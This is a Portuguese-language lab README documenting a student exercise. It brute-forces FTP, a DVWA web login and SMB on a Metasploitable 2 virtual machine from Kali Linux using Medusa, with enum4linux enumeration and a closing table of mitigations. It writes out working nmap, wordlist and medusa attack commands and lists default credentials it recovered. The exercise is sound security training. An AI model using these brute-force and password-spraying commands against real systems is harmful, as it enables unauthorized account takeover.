# Laboratório de Ataques de Brute Force com Medusa e Kali Linux
Este repositório documenta um laboratório prático de segurança da informação, com o objetivo de simular ataques de força bruta em diferentes serviços (FTP, formulário web via DVWA e SMB), utilizando o Kali Linux e a Medusa, em um ambiente controlado e isolado com o Metasploitable 2.
O projeto foi desenvolvido como parte do desafio de código da [DIO](https://www.dio.me/), com fins exclusivamente educacionais, visando compreender vulnerabilidades comuns de autenticação e propor medidas de mitigação.
---

Neste laboratório, o ataque em SMB foi conduzido como password spraying (poucas senhas testadas contra múltiplos usuários enumerados previamente), enquanto os ataques em FTP e DVWA seguiram a lógica de ataque de dicionário.

---
## Ambiente Utilizado
| Componente     | Detalhe                |
|-----------------------------------------|
| Hypervisor     | VirtualBox             |
| Atacante       | Kali Linux             |
| Alvo           | Metasploitable 2       |
| Rede           | Host-only              |

### Topologia de rede
[ Kali Linux ]
   IP: 192.168.56.10 

[Metasplotable 2]
   IP: 192.168.56.11

---

## Configuração do Ambiente
1. VMs importadas no VirtualBox (Kali Linux e Metasploitable 2).

2. Adaptador de rede host-only configurado em ambas as VMs, garantindo isolamento da rede externa.

3. Conectividade validada via ping entre as duas máquinas.

4. Reconhecimento inicial com Nmap:
    nmap -sV -p- 192.168.56.11

---

## Testes Realizados
### 1. Força Bruta em FTP
Wordlists utilizadas:
    echo -e "admin\nroot\nmsfadmin\nuser" > usuarios.txt
    echo -e "123456\npassword\nmsfadmin\nadmin\ntoor" > senhas.txt

Comando executado:
    medusa -h 192.168.56.11 -U usuarios.txt -P senhas.txt -M ftp

Resultado:
Não obtive nenhum resultado com sucesso com o ataque ao FTP
(/Imagens/AtaqueBruteForce.png)

---

### 2. Automação de Tentativas no DVWA (Web Form)
Acesso ao DVWA: http://192.168.56.11/dvwa/login.php

Comando executado:
    medusa -h 192.168.56.11 -U usuarios.txt -P senhas.txt -M http -m DIR:/dvwa/login.php

Resultado:
Obtive três resultados com sucesso
1 - Usuário: admin
    Password: 123456

2 - Usuário: msfadmin
    Resultado: 123456

3 - Usuário: user
    Password: 123456

(/Imagens/Ataque Formulário Web.png)

---
### 3. Password Spraying em SMB com Enumeração de Usuários
Enumeração de usuários:
    enum4linux 192.168.56.11

Usuários enumerados:
    administrator, guest, krbtgt, domain admins, root, bin, none

(/Imagens/Enumeração.png)

Ataque de password spraying:
    medusa -h 192.168.56.11 -U usuarios.txt -p "123456" -M smbnt

Resultado:
Não obtive nenhum resultado com sucesso
(/Imagens/Spraying.png)

---

## 4. Recomendações de Mitigação
Com base nas vulnerabilidades exploradas, seguem as recomendações de segurança:

| Vulnerabilidade                                                      | Mitigação recomendada                                                         |
|----------------------------------------------------------------------|-------------------------------------------------------------------------------|
| Senhas fracas/padrão                                                 | Políticas de senha forte e complexidade mínima obrigatória                    |
| Ausência de bloqueio de conta                                        | Implementar lockout após N tentativas falhas                                  |
| Falta de MFA                                                         | Habilitar autenticação multifator (MFA) em todos os serviços críticos         |
| Formulários web sem proteção                                         | Implementar CAPTCHA, rate limiting e WAF                                      |
| SMB vulnerável                                                       | Desabilitar SMBv1, restringir enumeração anônima de usuários                  |
| Falta de monitoramento                                               | Configurar alertas para múltiplas tentativas de login falhas (SIEM/IDS)       |
| Exposição desnecessária de serviços                                  | Restringir acesso a FTP/SMB via firewall, usar VPN para acesso administrativo |

---
Projeto desenvolvido como parte do desafio de código da [Digital Innovation One (DIO)](https://www.dio.me/), por Luiza Degan De Rizzo.
